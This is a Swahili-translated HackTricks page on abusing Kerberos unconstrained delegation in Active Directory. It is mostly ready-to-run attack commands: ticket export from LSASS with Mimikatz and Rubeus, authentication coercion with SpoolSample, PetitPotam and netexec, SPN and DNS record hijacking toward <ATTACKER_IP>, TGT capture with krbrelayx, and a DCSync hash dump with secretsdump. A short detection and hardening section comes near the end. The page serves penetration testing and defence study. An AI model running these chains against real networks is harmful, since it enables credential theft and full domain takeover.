# <span class="translation-source-anchor" id="unconstrained-delegation"></span>Uwakilishaji Bila Vikwazo

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>Ukabidhi usio na kikomo

Hiki ni kipengele ambacho Msimamizi wa Kikoa anaweza kukiweka kwenye **Kompyuta** yoyote ndani ya kikoa. Kisha, kila **mtumiaji anapoingia** kwenye Kompyuta, **nakala ya TGT** ya mtumiaji huyo **itatumwa ndani ya TGS** iliyotolewa na DC **na kuhifadhiwa kwenye kumbukumbu ya LSASS**. Kwa hiyo, ikiwa una haki za Msimamizi kwenye mashine hiyo, utaweza **kutoa tiketi na kujifanya watumiaji** kwenye mashine yoyote.

Kwa hiyo, ikiwa msimamizi wa kikoa ataingia kwenye Kompyuta iliyoamilishwa kipengele cha "Unconstrained Delegation", na una haki za msimamizi wa ndani kwenye mashine hiyo, utaweza kutoa tiketi na kujifanya Msimamizi wa Kikoa popote (kupandisha haki ndani ya kikoa).

Unaweza **kupata vipengee vya Kompyuta vilivyo na sifa hii** kwa kuangalia ikiwa sifa ya [userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>) ina [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>). Unaweza kufanya hivi kwa kutumia kichujio cha LDAP ‘(userAccountControl:1.2.840.113556.1.4.803:=524288)’, ambacho ndicho powerview hutumia:

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

Pakia tiketi ya Administrator (au mtumiaji mwathiriwa) kwenye kumbukumbu kwa kutumia **Mimikatz** au **Rubeus kwa** [**Kupitisha Tiketi**](pass-the-ticket.md).\
Maelezo zaidi: [https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**Maelezo zaidi kuhusu ukabidhi usio na kikomo kwenye ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**Kulazimisha Uthibitishaji**

Ikiwa mshambulizi ataweza **kuvamia kompyuta iliyoruhusiwa kutumia "Unconstrained Delegation"**, anaweza **kudanganya** **seva ya uchapishaji** ili **uingie kiotomatiki** kwenye kompyuta hiyo, **na kuhifadhi TGT** kwenye kumbukumbu ya seva.\
Kisha, mshambulizi anaweza kutekeleza shambulio la **Pass the Ticket ili kujifanya** akaunti ya kompyuta ya seva ya uchapishaji ya mtumiaji.

Ili kufanya seva ya uchapishaji iingie kwenye mashine yoyote, unaweza kutumia [**SpoolSample**](https://github.com/leechristensen/SpoolSample):

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

Ikiwa TGT imetoka kwa kidhibiti cha kikoa, unaweza kutekeleza [**shambulio la DCSync**](acl-persistence-abuse/index.html#dcsync) na kupata heshi zote kutoka kwa DC.\
[**Maelezo zaidi kuhusu shambulio hili kwenye ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

Pata hapa njia nyingine za **kulazimisha uthibitishaji:**


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

Mbinu nyingine yoyote ya kulazimisha uthibitishaji inayomfanya mwathiriwa athibitishe kwa **Kerberos** kwenye seva pangishi yako yenye ukabidhi usio na kikomo itafanya kazi pia. Katika mazingira ya kisasa, mara nyingi hii humaanisha kubadilisha mbinu ya kawaida ya PrinterBug na kutumia **PetitPotam**, **DFSCoerce**, **ShadowCoerce**, **MS-EVEN**, au mbinu za kulazimisha uthibitishaji zinazotumia **WebClient/WebDAV**, kutegemea ni kiolesura kipi cha RPC kinachoweza kufikiwa.

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>Kutumia vibaya akaunti ya mtumiaji/huduma yenye ukabidhi usio na kikomo

Ukabidhi usio na kikomo **hauhusiani na vipengee vya kompyuta pekee**. Akaunti ya **mtumiaji/huduma** pia inaweza kusanidiwa kuwa `TRUSTED_FOR_DELEGATION`. Katika hali hiyo, sharti la kivitendo ni kwamba akaunti lazima ipokee tiketi za huduma za Kerberos kwa **SPN inayomiliki**.

Hii husababisha njia 2 za kawaida sana za kushambulia:

1. Unapata nenosiri/hash ya **akaunti ya mtumiaji** yenye delegation isiyo na vikwazo, kisha **unaongeza SPN** kwenye akaunti hiyo hiyo.
2. Akaunti tayari ina SPN moja au zaidi, lakini mojawapo inaelekeza kwenye **jina la mpangishaji lililopitwa na wakati/lililoondolewa**; kuunda upya **rekodi ya DNS A** inayokosekana kunatosha kuteka nyara mtiririko wa uthibitishaji bila kurekebisha seti ya SPN.<sup>[[8]](#references)</sup>

Mtiririko wa chini kabisa wa Linux:

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- Hili ni muhimu hasa wakati principal isiyo na vikwazo ni **akaunti ya huduma** na una stakabadhi zake pekee, bila uwezo wa kutekeleza msimbo kwenye mpangishaji aliyejiunga na kikoa.
- Ikiwa mtumiaji lengwa tayari ana **SPN iliyopitwa na wakati**, kuunda upya **rekodi ya DNS** inayolingana kunaweza kuacha alama chache kuliko kuandika SPN mpya kwenye AD.
- Mbinu za hivi karibuni zinazolenga Linux hutumia `addspn.py`, `dnstool.py`, `krbrelayx.py`, na mbinu moja ya kulazimisha uthibitishaji; huhitaji kugusa mpangishaji wa Windows ili kukamilisha mfuatano huo.

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>Kutumia Vibaya Delegation Isiyo na Vikwazo kwa kutumia kompyuta iliyoundwa na mshambuliaji

Vikoa vya kisasa mara nyingi huwa na `MachineAccountQuota > 0` (chaguomsingi ni 10), hivyo kuruhusu principal yoyote iliyothibitishwa kuunda hadi objekti N za kompyuta. Ikiwa pia una tokeni yenye ruhusa ya `SeEnableDelegationPrivilege` (au haki zinazolingana), unaweza kuweka kompyuta mpya uliyounda iaminiwe kwa delegation isiyo na vikwazo na kukusanya TGT zinazoingia kutoka kwa mifumo yenye upendeleo.<sup>[[1]](#references)</sup>

Mtiririko wa jumla:

1) Unda kompyuta unayoidhibiti

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) Fanya jina la mpangishaji bandia liweze kutatuliwa ndani ya kikoa

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) Washa Delegation Isiyo na Vikwazo kwenye kompyuta inayodhibitiwa na mshambuliaji

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

Kwa nini hili hufanya kazi: kwa delegation isiyo na vikwazo, LSA kwenye kompyuta iliyowezeshwa kwa delegation huhifadhi TGT zinazoingia. Ukidanganya DC au seva yenye upendeleo ithibitishe kwa mpangishaji wako bandia, TGT yake ya kompyuta itahifadhiwa na inaweza kutolewa nje.

4) Anzisha krbrelayx katika hali ya kuhamisha nje na uandae nyenzo za Kerberos

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) Lazimisha uthibitishaji kutoka kwa DC/seva kwenda kwenye mpangishaji wako bandia

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

krbrelayx itahifadhi faili za ccache kompyuta inapothibitisha, kwa mfano:

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) Tumia TGT ya kompyuta ya DC iliyonaswa kutekeleza DCSync

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

Maelezo na mahitaji:

- `MachineAccountQuota > 0` huwezesha uundaji wa kompyuta bila upendeleo; vinginevyo unahitaji haki maalum.
- Kuweka `TRUSTED_FOR_DELEGATION` kwenye kompyuta kunahitaji `SeEnableDelegationPrivilege` (au kuwa msimamizi wa kikoa).
- Hakikisha jina linatatuliwa kuelekea kwenye mpangishaji wako bandia (rekodi ya DNS A) ili DC iweze kuufikia kwa FQDN.
- Kulazimisha uthibitishaji kunahitaji vekta inayofaa (PrinterBug/MS-RPRN, EFSRPC/PetitPotam, DFSCoerce, MS-EVEN, n.k.). Zima hizi kwenye DC ikiwezekana.
- Ikiwa akaunti ya mwathiriwa imewekwa alama ya **"Akaunti ni nyeti na haiwezi kukabidhiwa"** au ni mwanachama wa **Watumiaji Wanaolindwa**, TGT iliyosambazwa mbele haitajumuishwa kwenye tiketi ya huduma, kwa hivyo mnyororo huu hautatoa TGT inayoweza kutumika tena.<sup>[[9]](#references)</sup>
- Ikiwa **Credential Guard** imewezeshwa kwenye mteja/seva inayothibitisha, Windows huzuia **ukabidhi usio na masharti wa Kerberos**, jambo linaloweza kusababisha njia za kulazimisha zilizo halali zishindwe kwa mtazamo wa mwendeshaji.

Mawazo ya utambuzi na uimarishaji wa usalama:

- Toa tahadhari kuhusu Kitambulisho cha Tukio 4741 (akaunti ya kompyuta imeundwa) na 4742/4738 (akaunti ya kompyuta/mtumiaji imebadilishwa) wakati UAC `TRUSTED_FOR_DELEGATION` imewekwa.
- Fuatilia nyongeza zisizo za kawaida za rekodi za DNS A katika eneo la kikoa.
- Chunguza ongezeko kubwa la 4768/4769 kutoka kwa wapangishi usiotarajiwa na uthibitishaji wa DC kwa wapangishi wasiokuwa DC.
- Punguza `SeEnableDelegationPrivilege` kwa kundi dogo zaidi, weka `MachineAccountQuota=0` inapowezekana, na uzime Print Spooler kwenye DC. Tekeleza utiaji saini wa LDAP na uunganishaji wa chaneli.

### <span class="translation-source-anchor" id="mitigation"></span>Kupunguza hatari

- Punguza kuingia kwa DA/Admin kwenye huduma mahususi
- Weka "Akaunti ni nyeti na haiwezi kukabidhiwa" kwa akaunti zenye upendeleo.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [HTB: Delegate — vitambulisho vya SYSVOL → Kerberoast Lengwa → Ukabidhi Usio na Masharti → DCSync hadi DA](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – Kuhatarisha kikoa kupitia ukabidhi usio na vizuizi](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec (toleo lililotokana na CME)](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – Ukabidhi Usio na Masharti katika Active Directory](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – Kikundi cha Usalama cha Watumiaji Wanaolindwa](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – Kuhatarisha kikoa kupitia seva ya uchapishaji ya DC na ukabidhi wa Kerberos](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
